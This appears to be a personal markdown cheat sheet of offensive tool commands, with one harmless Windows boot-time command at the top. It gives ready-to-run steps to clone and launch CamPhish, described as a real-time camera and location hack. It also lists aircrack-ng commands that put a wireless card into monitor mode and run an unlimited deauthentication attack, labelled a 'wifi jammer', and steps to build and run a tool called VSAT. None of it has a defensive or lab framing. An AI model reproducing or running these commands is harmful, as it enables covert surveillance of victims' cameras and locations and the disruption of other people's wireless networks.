# pc uptime cheak
```systeminfo | find "System Boot Time:"```

# TOOL
# 1 
Real time cam hack + exit location hack

git clone https://github.com/techchipnet/CamPhish

cd CamPhish

killall cloudflared

chmod +x camphish.sh

bash camphish.sh

# 2
wifi jammer 

sudo airmon-ng check kill

- monitor mode

```sudo airmon-ng start wlan number ```

- nearby network

```sudo airodump-ng wlan number ```

- lock wifi

```sudo iwconfig wlan number  channel number```

- deauth attack

```sudo aireplay-ng --deauth 0 -a bssid wlan number```

# 3
git clone --branch main https://github.com/MatrixTM26/VSAT.git

cd VSAT

go build -o vsat ./cmd/vsat

chmod +x vsat

./vsat
